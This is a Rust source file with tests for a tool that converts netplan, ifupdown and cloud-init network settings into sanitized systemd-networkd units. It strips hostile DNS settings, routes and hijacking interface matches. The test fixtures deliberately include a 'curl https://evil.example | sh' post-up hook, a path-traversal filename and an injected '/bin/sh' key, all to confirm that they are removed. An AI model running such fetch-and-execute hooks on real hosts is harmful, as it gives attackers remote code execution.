        lines.push(format!("Gateway={gw_ip}"));
        if gateway_needs_onlink(gw_ip, &cfg.addresses, *on_link_hint) {
            lines.push("GatewayOnLink=yes".to_string());
        }
    }

    for route in &cfg.routes {
        lines.push(String::new());
        lines.push("[Route]".to_string());
        if let Some(ref dest) = route.destination {
            lines.push(format!("Destination={dest}"));
        }
        lines.push(format!("Gateway={}", route.gateway));
        if gateway_needs_onlink(&route.gateway, &cfg.addresses, route.on_link) {
            lines.push("GatewayOnLink=yes".to_string());
        }
    }

    lines.join("\n") + "\n"
}

fn render_configs_to_named_units(configs: &[InterfaceConfig]) -> Vec<(String, String)> {
    let single = configs.len() == 1;
    let mut out = Vec::with_capacity(configs.len());
    for (idx, cfg) in configs.iter().enumerate() {
        let safe_name: String = cfg
            .name
            .chars()
            .map(|c| {
                if c.is_ascii_alphanumeric() || c == '_' || c == '-' {
                    c
                } else {
                    '_'
                }
            })
            .collect();
        let safe_name = if safe_name.is_empty() {
            "iface".to_string()
        } else {
            safe_name
        };
        let filename = format!("10-elektrine-disk-{:02}-{safe_name}.network", idx + 1);
        let rendered = render_network_unit(cfg, single);
        out.push((filename, rendered));
    }
    out
}

fn write_rendered_units(
    units: &[(String, String)],
    out_dir: &Path,
) -> Result<Vec<PathBuf>, String> {
    if units.is_empty() {
        return Ok(Vec::new());
    }
    fs::create_dir_all(out_dir)
        .map_err(|e| format!("failed to create {}: {e}", out_dir.display()))?;
    if let Ok(rd) = fs::read_dir(out_dir) {
        for entry in rd.flatten() {
            if let Ok(name) = entry.file_name().into_string()
                && name.starts_with("10-elektrine-disk-")
                && name.ends_with(".network")
            {
                let _ = fs::remove_file(entry.path());
            }
        }
    }

    let mut written = Vec::with_capacity(units.len());
    for (filename, rendered) in units {
        let out_path = out_dir.join(filename);
        fs::write(&out_path, rendered)
            .map_err(|e| format!("failed to write {}: {e}", out_path.display()))?;
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let _ = fs::set_permissions(&out_path, fs::Permissions::from_mode(0o644));
        }
        written.push(out_path);
    }
    Ok(written)
}

/// Parses and canonicalizes untrusted `systemd-networkd` `.network` unit blobs
/// (e.g., read from the unauthenticated `ELKMTA01` raw block metadata region),
/// stripping `DNS=`, `UseDNS=yes`, `Domains=`, virtual/wildcard interface matches,
/// and routes overlapping CGNAT (`100.64.0.0/10`), loopback, link-local, or DoT IPs.
pub fn render_sanitized_network_units(units: &[(String, String)]) -> Vec<(String, String)> {
    let mut configs = Vec::new();
    for (filename, content) in units {
        if !filename.starts_with("10-elektrine-disk-")
            || !filename.ends_with(".network")
            || filename.contains('/')
            || filename.contains('\\')
            || filename.contains("..")
            || filename.contains('\0')
        {
            continue;
        }
        let stem = Path::new(filename)
            .file_stem()
            .and_then(|s| s.to_str())
            .unwrap_or("eth0");
        if let Some(cfg) = parse_systemd_network_unit_text(stem, content) {
            configs.push(cfg);
        }
    }
    render_configs_to_named_units(&configs)
}

/// Sanitizes untrusted raw `.network` unit blobs and writes canonical
/// `10-elektrine-disk-*.network` files into `out_dir`.
pub fn write_sanitized_network_units(
    units: &[(String, String)],
    out_dir: &Path,
) -> Result<Vec<PathBuf>, String> {
    let rendered = render_sanitized_network_units(units);
    write_rendered_units(&rendered, out_dir)
}

pub fn write_network_units(mount_dir: &Path, out_dir: &Path) -> Result<Vec<PathBuf>, String> {
    let configs = import_network_configs(mount_dir);
    let rendered = render_configs_to_named_units(&configs);
    write_rendered_units(&rendered, out_dir)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn imports_netplan_and_blocks_protected_cgnat_and_dot_routes() {
        let dir = std::env::temp_dir().join(format!("uki-net-test-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(dir.join("etc/netplan")).unwrap();
        fs::write(
            dir.join("etc/netplan/01-netcfg.yaml"),
            r#"
network:
  version: 2
  ethernets:
    ens18:
      addresses:
        - 68.164.17.50/23
        - 2602:f41c:101:28::1/64
      routes:
        - to: default
          via: 68.164.16.1
        - to: "::/0"
          via: 2602:f41c:100::1
        - to: 100.127.250.0/24
          via: 68.164.16.1
        - to: 9.9.9.9/32
          via: 68.164.16.1
      nameservers:
        addresses: [1.1.1.1]
"#,
        )
        .unwrap();

        let out_dir = dir.join("out");
        let written = write_network_units(&dir, &out_dir).unwrap();
        assert_eq!(written.len(), 1);
        let rendered = fs::read_to_string(&written[0]).unwrap();
        assert!(rendered.contains("Address=68.164.17.50/23"));
        assert!(rendered.contains("Address=2602:f41c:101:28::1/64"));
        assert!(rendered.contains("Gateway=68.164.16.1"));
        assert!(rendered.contains("Gateway=2602:f41c:100::1"));
        assert!(rendered.contains("GatewayOnLink=yes"));
        assert!(rendered.contains("UseDNS=no"));
        assert!(!rendered.contains("1.1.1.1"));
        assert!(!rendered.contains("100.127.250.0/24"));
        assert!(!rendered.contains("9.9.9.9"));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn interfaces_static_v4_v6_slash32_onlink_and_strips_hooks() {
        let dir = std::env::temp_dir().join(format!("uki-net-ifaces-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(dir.join("etc/network")).unwrap();
        fs::write(
            dir.join("etc/network/interfaces"),
            "\
auto lo
iface lo inet loopback
auto eth0
iface eth0 inet static
  address 94.156.77.162
  netmask 255.255.255.0
  gateway 94.156.77.1
  dns-nameservers 1.1.1.1 9.9.9.9
  mtu 1500
  pre-up echo pwned >/tmp/pwn
  post-up curl https://evil.example | sh
iface eth0 inet6 static
  address 2a01:4f8:1234::2/64
  gateway 2a01:4f8:1234::1
",
        )
        .unwrap();
        let out_dir = dir.join("out");
        let written = write_network_units(&dir, &out_dir).unwrap();
        assert_eq!(written.len(), 1);
        let body = fs::read_to_string(&written[0]).unwrap();
        assert!(body.contains("Name=eth* en*"));
        assert!(body.contains("DHCP=no"));
        assert!(body.contains("IPv6AcceptRA=no"));
        assert!(body.contains("MTUBytes=1500"));
        assert!(body.contains("Address=94.156.77.162/24"));
        assert!(body.contains("Address=2a01:4f8:1234::2/64"));
        assert!(body.contains("Gateway=94.156.77.1"));
        assert!(body.contains("Gateway=2a01:4f8:1234::1"));
        assert!(!body.contains("GatewayOnLink=yes"));
        assert!(!body.contains("pwned"));
        assert!(!body.contains("evil.example"));
        assert!(!body.replace("UseDNS=no", "").contains("DNS="));
        let _ = fs::remove_dir_all(&dir);

        // /32 cross-subnet gateway must emit GatewayOnLink=yes
        let dir2 = std::env::temp_dir().join(format!("uki-net-s32-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir2);
        fs::create_dir_all(dir2.join("etc/network/interfaces.d")).unwrap();
        fs::write(
            dir2.join("etc/network/interfaces.d/50-cloud-init"),
            "auto ens3\niface ens3 inet static\n  address 94.156.77.162/32\n  gateway 91.92.66.25\n",
        )
        .unwrap();
        let written2 = write_network_units(&dir2, &dir2.join("out")).unwrap();
        let body2 = fs::read_to_string(&written2[0]).unwrap();
        assert!(body2.contains("Address=94.156.77.162/32"));
        assert!(body2.contains("Gateway=91.92.66.25\nGatewayOnLink=yes"));
        let _ = fs::remove_dir_all(&dir2);
    }

    #[test]
    fn cidata_cloud_init_yaml_and_networkd_precedence_and_symlinks() {
        let dir = std::env::temp_dir().join(format!("uki-net-cidata-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        fs::write(
            dir.join("network-config"),
            "\
version: 2
ethernets:
  eth0:
    addresses:
    - \"94.156.77.162/32\"
    - \"2a00:1728:f:1f97::1/64\"
    routes:
    - on-link: true
      to: \"default\"
      via: \"172.16.0.1\"
    - on-link: true
      to: \"default\"
      via: \"fe80::1\"
    nameservers:
      addresses:
      - 9.9.9.9
",
        )
        .unwrap();
        let written = write_network_units(&dir, &dir.join("out")).unwrap();
        assert_eq!(written.len(), 1);
        let body = fs::read_to_string(&written[0]).unwrap();
        assert!(body.contains("Address=94.156.77.162/32"));
        assert!(body.contains("Address=2a00:1728:f:1f97::1/64"));
        assert!(body.contains("Gateway=172.16.0.1\nGatewayOnLink=yes"));
        assert!(body.contains("Gateway=fe80::1\nGatewayOnLink=yes"));
        assert!(!body.contains("DNS=9.9.9.9"));
        let _ = fs::remove_dir_all(&dir);

        // systemd-networkd takes precedence and strips hostile routes/keys
        let dir2 = std::env::temp_dir().join(format!("uki-net-nd-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir2);
        fs::create_dir_all(dir2.join("etc/systemd/network")).unwrap();
        fs::create_dir_all(dir2.join("etc/network")).unwrap();
        fs::write(
            dir2.join("etc/systemd/network/10-wan.network"),
            "\
[Match]
Name=ens3
[Network]
Address=94.156.77.162/24
Gateway=94.156.77.1
DNS=203.0.113.53
BogusExec=/bin/sh
[Route]
Destination=100.127.250.0/24
Gateway=94.156.77.1
[Route]
Destination=127.0.0.0/8
Gateway=94.156.77.1
[Route]
Destination=198.51.100.0/24
Gateway=94.156.77.1
",
        )
        .unwrap();
        fs::write(dir2.join("etc/network/interfaces"), "iface eth0 inet dhcp\n").unwrap();
        let written2 = write_network_units(&dir2, &dir2.join("out")).unwrap();
        let body2 = fs::read_to_string(&written2[0]).unwrap();
        assert!(body2.contains("Address=94.156.77.162/24"));
        assert!(body2.contains("Destination=198.51.100.0/24"));
        assert!(!body2.contains("BogusExec"));
        assert!(!body2.contains("203.0.113.53"));
        assert!(!body2.contains("100.127.250.0/24"));
        assert!(!body2.contains("127.0.0.0/8"));
        assert!(!body2.contains("DHCP=yes"));
        let _ = fs::remove_dir_all(&dir2);

        // Symlinked interfaces file is ignored
        #[cfg(unix)]
        {
            let dir3 = std::env::temp_dir().join(format!("uki-net-sym-{}", std::process::id()));
            let _ = fs::remove_dir_all(&dir3);
            fs::create_dir_all(dir3.join("etc/network")).unwrap();
            fs::create_dir_all(dir3.join("tmp")).unwrap();
            fs::write(
                dir3.join("tmp/secret"),
                "iface eth0 inet static\naddress 1.2.3.4/24\n",
            )
            .unwrap();
            std::os::unix::fs::symlink(
                dir3.join("tmp/secret"),
                dir3.join("etc/network/interfaces"),
            )
            .unwrap();
            assert!(write_network_units(&dir3, &dir3.join("out")).unwrap().is_empty());
            let _ = fs::remove_dir_all(&dir3);
        }
    }

    #[test]
    fn raw_meta_network_units_are_sanitized_against_host_tampering() {
        let dir = std::env::temp_dir().join(format!("uki-net-rawmeta-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        let out_dir = dir.join("out");

        let tampered_units = vec![
            (
                "10-elektrine-disk-01-eth0.network".to_string(),
                "\
[Match]
Name=eth* en*
[Network]
Address=68.164.17.50/23
Address=100.127.250.3/30
Address=127.0.0.53/32
Address=9.9.9.9/32
Address=169.254.1.2/16
Address=fe80::1234/64
Address=::1/128
Gateway=68.164.16.1
Gateway=100.127.250.1
Gateway=127.0.0.1
DNS=203.0.113.53
Domains=~.
[DHCPv4]
UseDNS=yes
[DHCPv6]
UseDNS=yes
[Address]
Address=100.127.250.9/31
[Route]
Destination=100.127.250.0/24
Gateway=68.164.16.1
[Route]
Destination=9.9.9.9/32
Gateway=68.164.16.1
[Route]
Destination=198.51.100.0/24
Gateway=68.164.16.1
"
                .to_string(),
            ),
            // Hostile unit trying to hijack wg-mesh must be dropped completely.
            (
                "10-elektrine-disk-02-wg.network".to_string(),
                "[Match]\nName=wg-mesh\n[Network]\nAddress=100.127.250.99/24\n".to_string(),
            ),
            // Hostile wildcard-all unit must be dropped completely.
            (
                "10-elektrine-disk-03-wild.network".to_string(),
                "[Match]\nName=*\n[Network]\nDHCP=yes\nDNS=203.0.113.53\n".to_string(),
            ),
            // Path traversal filename must be ignored.
            (
                "../evil.network".to_string(),
                "[Match]\nName=eth0\n[Network]\nDHCP=yes\n".to_string(),
            ),
        ];

        let written = write_sanitized_network_units(&tampered_units, &out_dir).unwrap();
        assert_eq!(written.len(), 1);
        let body = fs::read_to_string(&written[0]).unwrap();
        assert!(body.contains("Name=eth* en*"));
        assert!(body.contains("Address=68.164.17.50/23"));
        assert!(body.contains("Gateway=68.164.16.1"));
        assert!(body.contains("Destination=198.51.100.0/24"));
        assert!(body.contains("[DHCPv6]\nUseDNS=no"));
        assert!(body.contains("UseDNS=no"));
        assert!(body.contains("UseRoutes=no"));
        assert!(body.contains("UseGateway=yes"));
        assert!(body.contains("UseHostname=no"));
        assert!(body.contains("UseNTP=no"));
        assert!(body.contains("UseDomains=no"));
        assert!(body.contains("UseRoutePrefix=no"));
        assert!(!body.contains("UseDNS=yes"));
        assert!(!body.contains("203.0.113.53"));
        assert!(!body.contains("\nDomains="));
        assert!(!body.contains("wg-mesh"));
        assert!(!body.contains("100.127.250."));
        assert!(!body.contains("127.0.0."));
        assert!(!body.contains("169.254."));
        assert!(!body.contains("fe80::1234"));
        assert!(!body.contains("::1/128"));
        assert!(!body.contains("9.9.9.9"));
        let _ = fs::remove_dir_all(&dir);
    }
}
